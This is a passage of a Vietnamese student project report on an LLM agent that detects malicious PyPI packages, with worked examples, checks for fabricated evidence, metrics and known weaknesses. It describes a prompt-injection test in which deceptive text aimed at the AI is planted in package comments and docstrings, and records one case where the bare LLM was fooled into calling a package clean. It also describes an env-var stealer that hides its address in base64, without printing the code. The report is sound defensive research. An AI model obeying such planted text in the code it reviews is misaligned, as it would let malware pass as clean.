Gói tự nhận là "Simple HTTP helper", khi import thì gửi biến môi trường tới một địa chỉ giấu bằng base64.

| Bước | Ai | Chuyện gì xảy ra |
|---|---|---|
| 0 | Code | Triage thấy giải mã (E1), đọc biến môi trường (E2), gọi mạng (E3). Chỉ có **4 điểm**, nhưng vừa giải mã vừa gọi mạng nên lên **high** |
| 1 | LLM | Chọn `semgrep_scan`. Lý do ghi lại: "E1, E2: có giải mã rồi gọi mạng trong `__init__.py`, cần xác nhận hành vi" |
| 1 | Code | Semgrep báo **E4** `cmp198-env-exfil` ở `__init__.py` dòng 9. Mức high + ERROR + file tự chạy, nên chuyển sang bước xem mã |
| 1 | Code | Đưa đoạn mã dòng 7-9 (**E5**), ghi "tự chạy khi file này được import", hỏi 3 câu |
| 2 | LLM | Chưa biết gửi đi đâu, dùng lượt gọi thêm: `decode_string` |
| 2 | Code | Ra địa chỉ thật (**E6**, **E7**) |
| 3 | LLM | Kết luận độc, trích E5. Tao cố ý cho nó bịa thêm: "đào tiền ảo" trích **E99**, và một địa chỉ không có thật |
| 3 | Code | **Loại cả hai chỗ bịa**, ghi vào `unknowns` là "không có bằng chứng từ tool". Giữ hành vi có E5, tự thêm địa chỉ thật từ E7 |

**Sơ đồ 8. Ví dụ 7.1 theo thứ tự thời gian**

```mermaid
sequenceDiagram
    autonumber
    participant C as CODE
    participant L as LLM (trả lời viết sẵn)
    participant T as CÔNG CỤ
    C->>T: read_metadata
    T-->>C: thông tin gói
    Note over C,L: Quét nhanh: E1 giải mã, E2 đọc biến môi trường, E3 gọi mạng<br/>4 điểm, nhưng giải mã đi cùng gọi mạng nên lên HIGH
    C->>L: E1, E2, E3 và danh sách công cụ đang mở
    L->>C: Chọn semgrep_scan, lý do: cần xác nhận hành vi
    Note over C,L: Kiểm: công cụ đang mở, chưa gọi trùng
    C->>T: semgrep_scan
    T-->>C: cmp198-env-exfil ERROR, __init__.py dòng 9
    Note over C,L: Đánh số E4. High + ERROR + file tự chạy: dừng quét
    C->>L: E5 là đoạn mã dòng 7-9, tự chạy khi import. Hỏi 3 câu
    L->>C: Chưa biết gửi đi đâu, xin gọi decode_string
    C->>T: decode_string
    T-->>C: địa chỉ thật của nơi nhận
    Note over C,L: Đánh số E6, E7
    C->>L: E6, E7
    L->>C: Kết luận độc, trích E5. Kèm 2 chỗ bịa: E99 và một địa chỉ lạ
    Note over C,L: E99 không có, địa chỉ lạ không có: loại cả hai<br/>Tự thêm IOC từ E7 và mã ATT&CK
    Note over C,L: Báo cáo: độc, stealer, tin cậy cao
```

Ô vàng là việc CODE tự làm.

### 7.2. Gói sạch `whatismyip` bị báo nhầm

Gói này thật sự dùng để xem IP của máy.

| Bước | Ai | Chuyện gì xảy ra |
|---|---|---|
| 0 | Code | 5 điểm, mức medium |
| 1 | LLM | Chọn `guarddog_scan` |
| 1 | Code | GuardDog báo `threat-network-exfil-sysinfo` (gửi thông tin máy). Lên high, chuyển sang bước xem mã |
| 1 | Code | Đưa đoạn mã, ghi hai điều có lợi cho gói: hàm này **không tự chạy**, và gói **tự mô tả là công cụ lấy IP** |
| 2 | LLM | Tao cho nó trả lời tự mâu thuẫn: "hợp chức năng" nhưng vẫn kết luận "độc" |
| 2 | Code | Thấy mâu thuẫn, hạ xuống **nghi ngờ** |

Ví dụ này chạy trước khi có luật nâng lên "độc". Với code hiện tại, rule mạnh của GuardDog làm gói bị nâng lại thành **độc**: đây là một trong 5 gói sạch bị báo nhầm là độc ở lần chạy 30/12, và code mới vẫn chưa sửa được ca này.

Ví dụ này từng lộ một lỗi: code đưa cả link StackOverflow trong comment vào danh sách IOC. Lỗi đã sửa ngày 29/12, địa chỉ chỉ nằm trong comment không còn được tính.

---

## 8. Làm sao biết LLM chọn hợp lý, không ngẫu nhiên hay bịa?

Câu này gồm ba câu nhỏ, mỗi câu trả lời khác nhau.

### 8.1. Có ngẫu nhiên không?

Gần như không. Qwen chạy với `temperature=0` và `seed=0`, tức là luôn lấy từ có xác suất cao nhất. Cùng đầu vào thì thường ra cùng kết quả. Mình kiểm bằng cách chạy 3 lần và so.

Nhưng **ổn định không có nghĩa là đúng**: nó có thể sai giống nhau cả 3 lần.

### 8.2. Có bịa bằng chứng không?

Phần này code kiểm được:

| LLM bịa kiểu gì | Code làm gì |
|---|---|
| Trích mã E không tồn tại | Loại hành vi đó, đếm vào `unsupported_claims` |
| Nêu địa chỉ không có trong kết quả công cụ nào | Loại |
| Tự đặt tên họ, ATT&CK, luật YARA | Bỏ qua, code tự điền |
| Nói "độc" mà chỉ dựa vào dấu hiệu chung (gọi mạng, đọc file) | Hạ xuống "nghi ngờ" |
| Nói "độc" nhưng tự trả lời là hợp chức năng | Hạ xuống "nghi ngờ" (trừ khi OSV/VirusTotal đã xác nhận) |
| Nói "sạch" trong khi có dấu hiệu mạnh, mã giấu, file nhị phân lạ, hoặc chưa xem mã | Nâng lên "nghi ngờ", có rule mạnh, mã giấu hoặc hành vi độc ở file tự chạy thì nâng tiếp lên "độc" (Bước 6) |
| Nói "nghi ngờ" mà không công cụ nào thấy gì | Hạ xuống "sạch", tin cậy thấp, ghi lại điều nó nghi (Bước 6) |

### 8.3. Lý do chọn công cụ có hợp lý không?

LLM bắt buộc ghi `thought`: bằng chứng nào hoặc câu hỏi nào khiến nó chọn công cụ này. Câu đó nằm trong nhật ký `logs/*.jsonl`.

**Nhưng phải nói thẳng: hiện code chỉ ghi lại `thought`, không kiểm nó đúng hay sai.** `thought` là lời LLM tự kể, có thể nghe hợp lý mà không phải lý do thật. Ví dụ 7.1 có đúng lỗi này: `thought` ghi E2 là gọi mạng, trong khi E2 là đọc biến môi trường, còn gọi mạng là E3. Code vẫn cho qua.

Nếu thầy hỏi, đừng trả lời "có thought nên biết là hợp lý".

Cái mình có hiện nay là **khung giới hạn**: LLM chỉ chọn trong các công cụ đang mở, không gọi lặp mãi, và những lần chuyển quan trọng nhất (dừng, xem mã, quét sau khi có OSV) do code quyết. Chọn dở thì tốn bước, còn bằng chứng bịa vẫn bị loại.

### 8.4. Cách chứng minh và kết quả

**Cách 1: chấm từng lần chọn từ nhật ký.** Một lần chọn là *hợp lý* khi đủ hai điều:
- `thought` nhắc tới bằng chứng **đã có trước đó**;
- công cụ được chọn đúng với tình huống theo bảng này:

| Chọn | Chỉ hợp lý khi trước đó |
|---|---|
| `semgrep_scan`, `guarddog_scan` | Có dấu hiệu trong mã, và chưa quét bằng công cụ đó |
| `read_file` | Có bằng chứng trỏ tới đúng file đó |
| `decode_string` | Chuỗi đem giải có thật trong gói |
| `hash_lookup` | Mã ít dấu hiệu, hoặc đang phân vân |
| `check_typosquat` | Tên gói lạ hoặc giống gói khác |

> Tỉ lệ chọn hợp lý = số lần hợp lý / tổng số lần LLM chọn công cụ

**Cách 2: so với chọn bừa.** Cho máy bốc ngẫu nhiên một công cụ đang mở, ở đúng các tình huống đó, rồi chấm cùng tiêu chí. LLM hơn hẳn thì mới nói được là nó không chọn bừa. Đây là câu trả lời mạnh nhất cho thầy.

**Cách 3: đổi đầu vào xem có đổi theo không.** Lấy một gói có chuỗi base64, xóa chuỗi đó rồi chạy lại. Nếu LLM vẫn gọi `decode_string` thì nó đang làm theo thói quen, không theo bằng chứng.

**Kết quả cách 1 và 2** trên 792 lần chọn của 200 gói, lần chạy chính thức thứ nhất (lệnh `python -m eval.tool_choice <thư mục kết quả>`):

| | Tỉ lệ chọn hợp lý |
|---|---|
| LLM | 76,3% (604/792) |
| Bốc ngẫu nhiên trong các công cụ đang mở | 58,4% |

LLM hơn chọn bừa 17,9 điểm phần trăm (khoảng tin cậy 95%: 14,1 đến 21,6), nên nói được là nó không chọn bừa. Nó chọn tốt nhất ở `guarddog_scan` (98,6% hợp lý) và `read_file` (91,2%), kém ở `semgrep_scan` (65,3%) và `hash_lookup` (63,5%). Cách 3 chưa làm.

---

## 9. Kết quả đo

**Trạng thái ngày 31/12:** đã chạy chính thức xong 200 gói × 3 lần và 10 cặp prompt injection, 640 lượt, không lượt nào lỗi. Sau lượt này code phần sau câu trả lời của LLM được sửa thêm, và kết quả được dựng lại từ đúng 3.409 câu trả lời LLM đã ghi, không gọi lại LLM. **Các số "code mới" dưới đây là số dựng lại.** Lời nhắc gửi LLM giống hệt từng chữ giữa hai bản code, nên chạy lại từ đầu cũng nhận đúng các câu trả lời đó. Cấu hình máy, thời gian, token và số của từng gói nằm ở `SO-LIEU-CUOI.md` và `SO-LIEU-TUNG-GOI.xlsx`, từng nhận định đúng sai ở `BANG-AGENT-NOI-THUC-TE.xlsx`, nhật ký ở `eval/results/20261231_*`.

### 9.1. Kết luận độc, nghi ngờ, sạch

Code cũ, một lần chạy trong máy ảo ngày 30/12, Qwen2.5-7B, tắt OSV:

| Gói thật là | Agent nói độc | Agent nói nghi ngờ | Agent nói sạch |
|---|---|---|---|
| Độc (100) | **82** | 14 | 4 |
| Sạch (100) | 5 | 14 | **81** |

- Đúng nhãn (chấm chặt): 163/200 = 81,5%.
- Phát hiện (gói độc bị nói độc hoặc nghi ngờ): 96/100.
- Báo nhầm (gói sạch bị nói độc hoặc nghi ngờ): 19/100.

Code mới, từ lượt chạy chính thức 31/12, Qwen2.5-7B trên GPU, tắt OSV. Bảng là lần 1, hai lần sau gần như y hệt:

| Gói thật là | Agent nói độc | Agent nói nghi ngờ | Agent nói sạch |
|---|---|---|---|
| Độc (100) | **91** | 4 | 5 |
| Sạch (100) | 6 | 2 | **92** |

- Đúng nhãn: 183/200 = 91,5% ở cả 3 lần. Code lúc chạy là 182/200, gói sạch `getmac` hết bị nghi oan sau khi sửa.
- Phát hiện (nói độc hoặc nghi ngờ): 95/100.
- Báo nhầm: 8/100, giảm từ 19.
- Nếu lấy nguyên câu trả lời của LLM, chưa qua các luật kiểm lại của code, thì chỉ đúng 156/200 = 78%. Code nâng lên 91,5%.
- 5 gói độc bị nói sạch: `aiohttp-libscss`, `juphelp`, `requetses`, `my-fun-tools`, `lightning`.
- 6 gói sạch bị nói độc: `delegator.py`, `knockknock`, `pooch`, `psutil`, `pyminifier`, `whatismyip`. Riêng `delegator.py` ở lần 3 chỉ bị nói nghi ngờ.

**Cách chấm khi agent nói "nghi ngờ":**

| Gói thật là | Chấm chặt (đúng nhãn) | Chấm theo cảnh báo |
|---|---|---|
| Độc | Sai | Đúng, vì đã cảnh báo |
| Sạch | Sai | Báo nhầm |

**Phải nói thẳng khi trình bày:** code đã được chỉnh nhiều lần sau khi xem kết quả của chính 200 gói này. Bản đầu tiên chỉ đúng 70,5% (gói độc 57/33/10, gói sạch 3/13/84). Vì vậy mọi số trên 200 gói này là số lạc quan. Muốn có số khách quan thì phải chạy trên gói chưa từng xem và có đáp án.

Có một phép thử nhỏ trên 88 gói chưa dùng để chỉnh `static_facts` (59 độc, 29 sạch). Các gói này chưa có đáp án IOC và ATT&CK nên chưa tính được F1, chỉ đếm được:

| `static_facts` tìm thấy | 100 gói độc để chấm | 59 gói độc chưa dùng để chỉnh | 100 gói sạch để chấm | 29 gói sạch chưa dùng để chỉnh |
|---|---|---|---|---|
| Có ít nhất một mã ATT&CK | 88% | 88% | 52% | 48% |
| Có ít nhất một IOC | 86% | 85% | 33% | 24% |
| Có dấu hiệu mạnh | 71% | 75% | **0%** | **0%** |

Tỉ lệ hai bên gần nhau, nên luật có vẻ không chỉ khớp riêng 200 gói. Nhưng một số gói trong 59 gói này cùng họ với gói dùng để chỉnh, nên đây chưa phải bằng chứng chắc chắn.

### 9.2. So với bảng chỉ số của thầy

**F1 của IOC, ATT&CK và hành vi** (chấm chặt, đủ 200 gói):

| | Code cũ (30/12) | Code lúc chạy chính thức | Code sau khi sửa | Mục tiêu của thầy |
|---|---|---|---|---|
| IOC: Precision / Recall / F1 | 0,68 / 0,52 / 0,59 | 0,76 / 0,89 / 0,82 | 0,84 / 0,88 / **0,86** | 0,8 / 0,7 / 0,75 |
| ATT&CK: Precision / Recall / F1 | 0,90 / 0,45 / 0,60 | 0,83 / 0,84 / 0,83 | 0,84 / 0,84 / **0,84** | 0,8 / 0,7 / 0,75 |
| Hành vi: Precision / Recall / F1 | Chỉ chấm nháp 25 gói | Chưa chấm | 0,84 / 0,79 / **0,82** | 0,8 / 0,7 / 0,75 |

- Cả ba nhóm đều đạt mục tiêu.
- Chỉ tính trên 100 gói độc thì F1 của IOC là 0,89 và của ATT&CK là 0,85.
- IOC và ATT&CK gần như cùng một điểm ở cả 3 lần. Hành vi là trung bình 3 lần: F1 lần lượt 0,81; 0,82; 0,83.
- Hành vi được chấm từng câu theo đáp án. Quy tắc chấm ở mục 2.1 của `SO-LIEU-CUOI.md`.
- **Phần lớn hành vi đúng là do code ghép:** khoảng 102 câu mỗi lần, LLM viết 17 đến 19 câu.
- **Đáp án có bổ sung một lần sau khi xem kết quả:** thêm lệnh đào Monero của `bo3to` và `setuptolos`, lấy từ mã thật. Theo đáp án cũ thì ba nhóm vẫn đạt (`SO-LIEU-CUOI.md` mục 2.1).
- Máy chấm `eval.metrics` in ra số cao hơn (IOC 0,88, ATT&CK 0,91, hành vi 0,84), vì nó bỏ qua các dòng chưa rõ đúng sai và 71 gói sạch không có đáp án chi tiết. Bảng trên tính hết các dòng đó là sai.
- Đáp án trong repo đã che token và webhook. Khi chấm phải dùng bản có giá trị thật, để trong máy ảo, nếu không thì khoảng 19 IOC đúng bị tính là sai.

**Vì sao số code cũ thấp hơn các bản tài liệu trước (0,85 và 0,76)?** Số trước chỉ tính trên 25 gói độc đầu tiên. Số này tính trên cả 100 gói độc có đủ đáp án, và chấm chặt hơn: nhận định nào máy chưa xác nhận được thì tính luôn là sai.

**Các chỉ số còn lại:**

| Nhóm | Chỉ số | Mục tiêu | Code cũ (30/12) | Code mới |
|---|---|---|---|---|
| Chính xác | Hành vi: P / R / F1 | 0,8 / 0,7 / 0,75 | 0,75 / 0,83 / 0,79, chấm nháp trên 25 gói | **0,84 / 0,79 / 0,82** |
| | Verdict | 100% mẫu lab | 81,5% (163/200) | **91,5%** (183/200) |
| Tin cậy | Tỉ lệ bịa | ≤ 5% | 0,7% (1/152), chấm nháp | **0%** với IOC (0/732) và hành vi (0/684) |
| | Có dẫn chứng | ≥ 90% | 92,1% (140/152), chấm nháp | **93,2%** (2645/2837), xem giải thích dưới bảng |
| | Ổn định 3 lần | ≥ 80% | Chưa đo | **98,9%** (1001/1012 nhận định) |
| Phát hiện | Luật YARA | TPR ≥ 90%, FPR = 0 | Xem mục 9.3 | TPR **93%**, FPR **0** (mục 9.3) |
| An toàn | Bị prompt injection lừa | 0% | Chưa đo | **0/10** ở kết luận cuối, xem mục 9.4 |
| Hiệu quả | Trung bình mỗi gói | Ghi đủ | 5,6 bước; 4,9 lần gọi công cụ; 0,06 lần lỗi; 16.152 token; 142 giây; LLM chiếm 5,2 GB RAM | 5,6 bước; 6,0 lần gọi công cụ; 0,1 lần lỗi; 16.601 token; 25,7 giây; LLM chiếm 4,5 GB VRAM |

- **Có dẫn chứng:** 2645/2837 nhận định có bằng chứng nằm trong kết quả công cụ. Nếu đòi thêm là phải ghi đúng tên công cụ đã tìm ra nó thì còn 90,3% (2563/2837). Phần không có dẫn chứng chủ yếu là mã T1195.002, code suy ra từ kết luận "độc".
- **Tỉ lệ bịa:** máy đối chiếu bằng chứng của từng IOC và hành vi với nhật ký, không thấy cái nào giả. 22 câu hành vi máy không kiểm được vì nhật ký bị cắt ngắn. Mã ATT&CK do code điền theo rule nên LLM không bịa được. Bằng chứng có thật không có nghĩa câu mô tả đúng: câu sai đã tính vào Precision của hành vi. Code đã tự chặn 27 nhận định không có bằng chứng trong 600 lượt.
- **Thời gian:** LLM chiếm khoảng 86%, các công cụ khoảng 12%. Có 5 gói chậm thêm vài giây vì giữa chừng phải nạp lại mô hình.

"Chấm nháp" là chấm 89 dòng máy không tự chấm được, chưa duyệt nên không dùng làm số chính thức.

### 9.3. Luật YARA

Đo trên 91 luật sinh từ các gói độc ở lần chạy chính thức:

| Kiểm gì | Đúng như lúc chạy | Sau khi sửa | Mục tiêu |
|---|---|---|---|
| Bắt được chính gói sinh ra nó | 91/91 | **91/91** | |
| TPR trung bình trên gói cùng họ, tính cả gói gốc | 0,92 | **0,93** | ≥ 0,90 |
| Bắt nhầm trong 100 gói sạch để chấm | 3 gói | **0** | 0 |
| Bắt nhầm trong 29 gói sạch không dùng để chấm | 2 gói | **0** | 0 |
| Bắt nhầm trong 30.057 file Python có sẵn trên Kali | 13 file | **0** | 0 |

Mọi ca bắt nhầm đều do một luật, của gói `reuquests`: nó lấy cả `.ssh/known_hosts` làm dấu hiệu, trong khi thư viện SSH sạch như `paramiko` cũng đọc file này. Code giờ bỏ các đường dẫn chung kiểu đó. Cột "sau khi sửa" là dựng lại luật từ đúng các báo cáo đã chạy, không cần gọi lại LLM. Luật sau khi sửa nằm ở `eval/results/20261231_dung-lai-code-moi/yara/`, thiếu 8 luật bị Windows Defender nhận nhầm là mã độc.

Điểm yếu phải nói thẳng:

- **Bắt biến thể kém hơn con số 0,93.** Chỉ tính các gói *khác* cùng họ, không tính gói gốc, thì TPR trung bình là 0,81 (53 luật có gói cùng họ). Kẻ tấn công đổi cả địa chỉ lẫn mã thì luật sót. Yếu nhất là các họ `whitesnake`, `roboat`, `bondonioanderas_miner`.
- **Trên gói không dùng để chấm:** ghép từng luật với từng gói cùng họ thì trúng 101/120 lần (84%). Một phần các gói này nằm trong kho tham chiếu dùng để chỉnh luật.
- **Agent kết luận sai thì luật cũng sai theo.** 6 gói sạch bị nói nhầm là độc cũng bị viết luật. Bảng trên không tính các luật đó.
- Cách viết luật được sửa sau khi xem kết quả trên chính 200 gói này.
- **TPR in trong từng báo cáo (trung bình 0,2) không dùng để đánh giá được.** Lúc chạy, agent chấm luật trên bộ cũ 25 gói, phần lớn không có gói cùng họ để so. Số 0,93 đo lại theo họ trên đủ 200 gói.

### 9.4. Chống prompt injection

Lấy 10 gói độc thật, không nằm trong 200 gói chấm. Mỗi gói có một bản gốc và một bản chèn câu lừa AI vào chú thích, docstring hoặc mô tả.

**Kết quả chính: không gói nào bị câu lừa làm đổi kết luận cuối (0/10).**

| | Bật lớp chống `<data>` | Tắt lớp chống |
|---|---|---|
| Kết luận cuối vẫn là "độc" ở bản có câu lừa | **10/10** | **10/10** |
| Riêng LLM bị lừa thành "sạch" | 1/9 | 0/9 |

Dòng 1 càng cao càng tốt, dòng 2 càng thấp càng tốt. Dòng 2 chỉ có 9 cặp vì mỗi bên có một cặp LLM nói sạch ngay từ bản gốc. Ca LLM bị lừa đã được code nâng lại thành "độc".

**Phải nói thẳng:** cả hệ thống chống được câu lừa, nhưng chưa chứng minh được là nhờ lớp `<data>`, vì tắt đi thì kết luận cuối vẫn 10/10. Thứ giữ chắc kết luận là luật kiểm lại của code (Bước 6). Mẫu chỉ có 10 cặp, chạy một lần, nên chênh lệch 1/9 và 0/9 không nói lên điều gì.

### 9.5. So với chỉ dùng GuardDog

| Trên 200 gói | Gói độc có cảnh báo | Gói sạch bị báo nhầm |
|---|---|---|
| GuardDog, tính mọi rule | 100/100 | 94/100 |
| GuardDog, chỉ tính rule `threat-*` | 86/100 | 35/100 |
| Agent (nói độc hoặc nghi ngờ) | 95/100 | **8/100** |

Lợi ích chính của agent là giảm báo nhầm. Phần lớn mẫu DataDog do chính GuardDog tìm ra, nên số phát hiện của GuardDog ở đây cao hơn thực tế. GuardDog chạy khoảng 1 giây mỗi gói, nhanh hơn agent nhiều.

### 9.6. Còn thiếu

- Nhóm đọc lại một phần nhãn hành vi.
- Nhóm xem lại phần hành vi và ATT&CK của 75 đáp án bổ sung sau. Phần IOC đã duyệt.
- So với Qwen 3B.

---

## 10. Điểm yếu cần biết trước

1. **LLM có thể hiểu sai đoạn mã thật.** Code biết E5 có thật, không biết câu mô tả E5 có đúng không. Phải có người hoặc AI khác đọc lại.
2. **Lý do chọn công cụ không được kiểm lúc chạy.** Chỉ chấm lại sau từ nhật ký: 76,3% hợp lý (mục 8.4).
3. **Danh sách IOC vẫn còn rác.** Cứ 6 IOC agent nêu thì khoảng 1 cái không có trong đáp án. Link tài liệu, ảnh, file log và dịch vụ công khai đã được loại, nhưng địa chỉ API hợp lệ vẫn có thể lọt vào, nhất là khi gói sạch bị nói nhầm là độc.
4. **Kết luận phụ thuộc nhiều vào luật cố định của code.** Rule mạnh ở mức dừng sớm mà trúng nhầm gói sạch thì code nâng thành "độc", dù LLM nói khác. Lần chạy 30/12 có hai gói sạch bị như vậy.
5. **Gói có thể nói dối trong phần mô tả** để LLM trả lời "hợp chức năng", khi đó kết luận "độc" có thể bị hạ xuống "nghi ngờ" nếu không có rule mạnh giữ lại. Bộ 10 cặp prompt injection chưa lừa được kết luận cuối (mục 9.4), nhưng bộ này còn nhỏ.
6. **Quét nhanh không phủ hết mọi lời gọi nguy hiểm.** Gói lọt xuống mức low chỉ còn Semgrep quét. Cả hai cùng không thấy gì thì gói độc có thể được kết luận lành.
7. **Triage không tách được độc và sạch**, chỉ dùng để mở công cụ.
8. **Luật YARA bắt biến thể chưa tốt** (mục 9.3). Gói khác cùng họ chỉ bắt được khoảng 81%.
9. **`static_facts` không gỡ được mọi kiểu giấu mã.** Mã biên dịch sẵn (marshal), khóa lấy từ mạng, hoặc cách giải lạ thì nó dừng và không đoán. Ví dụ còn sót: `aiolrucache`.
10. **Code được chỉnh trên chính 200 gói dùng để chấm** (mục 9.1). Lần sửa cuối còn dựa trên kết quả của chính lượt chính thức. Phải nói rõ điều này khi trình bày.
11. **Lần chạy chính thức không có key VirusTotal và OTX.** Agent vẫn gọi `hash_lookup` nhưng không nhận được gì, nên kết quả hoàn toàn dựa vào đọc mã.

---

## 11. Câu thầy có thể hỏi

**Đã có Semgrep, GuardDog sao còn cần LLM?**
Máy quét chỉ biết "khớp mẫu". Nó báo `whatismyip` là gửi thông tin máy, trong khi đó đúng là việc của gói. Cần LLM đọc ngữ cảnh để phân biệt.

**Có LLM sao còn cần Semgrep, GuardDog?**
LLM 7B không đọc hết được gói lớn và có thể bịa. Máy quét chỉ đúng chỗ cần đọc và cho bằng chứng để kiểm lại LLM.

**Agent có thật sự tự quyết không, hay code quyết hết?**
Cả hai. LLM chọn công cụ và kết luận. Code giới hạn lựa chọn, bắt xem mã và kiểm bằng chứng. Mình cố ý làm vậy vì mô hình 7B để tự do thì hay đi lạc và gọi lặp. Code còn sửa được kết luận theo luật cố định, nhưng nhãn gốc của LLM luôn được lưu để tách công của hai bên (Bước 6).

**Gỡ mã giấu như vậy có phải là chạy mã độc không?**
Không. Code đọc cấu trúc của mã rồi tự tính lại đúng các phép biến đổi chuỗi trong danh sách cho phép. Lệnh `exec` hay `eval` của gói không bao giờ được gọi. Việc này vẫn làm trong máy ảo.

**Có `static_facts` rồi thì LLM còn làm gì?**
LLM vẫn chọn công cụ, đọc mã theo ngữ cảnh, kết luận và mô tả hành vi. `static_facts` chạy sau khi LLM đã trả lời, để điền đủ IOC, ATT&CK, bổ sung hành vi và chặn trường hợp LLM bỏ qua bằng chứng rõ ràng. Nói thẳng: phần mô tả hành vi đúng hiện nay chủ yếu do code ghép, vì mô hình 7B hay gộp cả gói vào một câu chung.

**Sao biết LLM không bịa?**
Mỗi hành vi phải trích mã E có thật, không có thì bị loại. Ở lần chạy chính thức không có IOC nào bị bịa (0/732) và không hành vi nào dẫn bằng chứng giả. Bằng chứng thật vẫn có thể bị mô tả sai: khoảng 1 trong 6 câu hành vi là sai.

**Sao biết nó chọn công cụ hợp lý?**
Nhóm chấm 792 lần chọn từ nhật ký: LLM hợp lý 76,3%, bốc ngẫu nhiên chỉ 58,4% (mục 8.4).

**Vì sao cho 3 điểm, 2 điểm, mốc 8?**
Điểm đặt theo độ hiếm của dấu hiệu ở gói sạch, mốc đặt thấp để tránh bỏ sót. Đây là số kinh nghiệm, nhóm có đo lại tần suất để kiểm tra (bước 2, mục "Vì sao đặt điểm và mốc như vậy").

**Sao có nhãn "nghi ngờ", không chia hẳn độc và sạch?**
Để agent không phải đoán bừa khi thiếu bằng chứng. Nó không được lợi khi chấm: chấm chặt thì "nghi ngờ" luôn sai, chấm theo cảnh báo thì gói sạch bị "nghi ngờ" vẫn tính là báo nhầm.

**Dừng sớm có làm kết luận sai không?**
Dừng sớm chỉ là ngừng gọi thêm công cụ. LLM vẫn phải xem mã rồi mới kết luận, và có thể kết luận là sạch.

---

## 12. Thuật ngữ

| Từ | Nghĩa |
|---|---|
| Agent | Chương trình cho LLM tự chọn công cụ để giải quyết việc |
| ReAct | Vòng lặp Suy nghĩ – Hành động – Quan sát |
| Observation | Kết quả công cụ đưa lại cho LLM đọc |
| Triage | Phân loại sơ bộ xem gói đáng nghi tới đâu |
| IOC | Dấu vết của mã độc: URL, IP, tên miền, webhook |
| ATT&CK | Bảng mã các kỹ thuật tấn công của MITRE |
| YARA | Luật để nhận ra file mã độc cùng loại |
| Precision | Trong những gì agent nêu, bao nhiêu phần là đúng |
| Recall | Trong đáp án, agent tìm được bao nhiêu phần |
| F1 | Điểm gộp của Precision và Recall |
| TPR / FPR | Tỉ lệ bắt đúng gói độc / tỉ lệ bắt nhầm gói sạch |
| Typosquat | Đặt tên nhái gói nổi tiếng |
| Prompt injection | Chèn câu lệnh vào dữ liệu để lừa LLM |
| Dừng sớm | Đủ dấu hiệu nên không gọi thêm công cụ, chuyển sang xem mã và kết luận |
| Họ mã độc | Nhóm mẫu cùng tác giả hoặc cùng bộ mã |

## 13. Muốn xem code thì mở file nào

| Muốn hiểu | File |
|---|---|
| Vòng lặp, chuyển bước, kiểm cuối | `agent/react_loop.py` |
| Chấm điểm, mức nghi ngờ, nâng mức, dừng sớm | `agent/triage.py` |
| Đánh số bằng chứng, loại nhận định bịa | `agent/evidence.py` |
| Bước xem mã | `agent/verify.py` |
| Chặn kết luận "sạch", nâng lên "độc", hạ xuống "sạch" | `agent/guard.py` |
| Gỡ mã giấu mà không chạy mã | `tools/static_eval.py` |
| Tìm IOC, ATT&CK, hành vi sau khi gỡ | `tools/static_facts.py` |
| Ghép kỹ thuật thành câu hành vi | `agent/behaviors.py` |
| Bảng tên kỹ thuật ATT&CK | `agent/attack.py` |
| Câu lệnh gửi cho LLM | `agent/prompts.py` |
| Sinh luật YARA | `agent/yara_post.py` |
| Danh sách công cụ được phép | `tools/registry.py` |
| Rule Semgrep của nhóm | `rules/semgrep/pypi_malicious.yml` |
| Nhật ký từng lần chạy | `logs/*.jsonl` |

---

## 14. Khai báo dùng AI

Có dùng Claude làm công cụ hỗ trợ ở bốn việc: viết code, soạn và soát 75 trong 100 đáp án chi tiết theo mã nguồn, chấm nhãn hành vi, và soạn tài liệu số liệu. Nhóm đã đọc và duyệt phần IOC ngày 31/12/2026. Nhãn hành vi chưa có người chấm độc lập. LLM chạy bên trong agent là Qwen2.5-7B trên máy của nhóm.
